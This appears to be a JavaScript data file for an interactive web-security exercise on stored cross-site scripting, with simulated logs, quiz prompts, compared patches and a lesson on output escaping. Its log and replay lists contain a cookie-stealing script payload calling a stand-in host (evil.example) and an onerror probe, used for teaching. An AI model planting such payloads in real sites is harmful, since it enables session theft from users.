'use strict';
translateIncident('en', 'xss', {
  title:'Users are being logged out en masse',
  brief:'Many users report losing their login session after opening an article page that has comments. Log from web-02:',
  logAsk:'Click the log line that shows signs of an attack.',
  logs:[
    '11:40:02 POST /comment.php  body="Great article!"                                 302',
    '11:40:09 POST /comment.php  body="<script>fetch(\'//evil.example/?c=\'+document.cookie)<\/script>"  302',
    '11:40:15 GET  /post.php?id=77                                                     200',
    '11:40:31 POST /comment.php  body="Is the condition x<y and y>z correct?"          302',
    '11:41:03 GET  /post.php?id=77                                                     200'],
  logOk:'Correct. The comment contains a script tag that sends cookies to another server. This is stored XSS: the malicious code is saved and runs for everyone who views the page.',
  codeAsk:'Click the template line that printed the malicious code into the page.',
  codeOk:'Correct. The comment body is printed straight into the HTML without escaping, so the browser runs it as the page\'s own code.',
  near:{3:'This line already escapes correctly. Compare it with the line below.'},
  patches:[
    {name:'Remove tags with strip_tags()',
     out:['Script tag removed','img tag removed','Shows "Is the condition xz correct?", content lost','Displayed correctly'],
     verdict:'It blocks the attack but causes a regression: strip_tags() treats "<y and y>" as a tag and removes it, corrupting the content of a legitimate comment.'},
    {name:'Escape on output with htmlspecialchars()',
     out:['Shown as text, does not run','Shown as text, does not run','Correctly shows "x<y and y>z"','Displayed correctly'],
     verdict:'Every special character is converted to an HTML entity. The browser displays them as text, and legitimate content stays intact.'},
    {name:'Remove the <script> string',
     out:['Opening tag removed, script does not run','onerror still runs JavaScript','Browser treats "<y and y>" as a tag, content lost','Displayed correctly'],
     verdict:'XSS does not need a script tag. Event attributes such as onerror can still run code, so this blacklist misses the fix.'}],
  replay:['<script>fetch(\'//evil.example/?c=\'+document.cookie)<\/script>','<img src=x onerror=alert(1)>','Is the condition x<y and y>z correct?','Great article!'],
  lesson:{title:'Cross-site scripting (stored XSS)',points:[
    'Cause: user data is printed into HTML without escaping.',
    'Escape at output time, for the right context. For HTML content: htmlspecialchars($s, ENT_QUOTES, \'UTF-8\').',
    'Filtering or removing tags is easy to bypass and easily breaks legitimate data.',
    'Additional layers of defense: HttpOnly cookies and Content-Security-Policy.']}
});
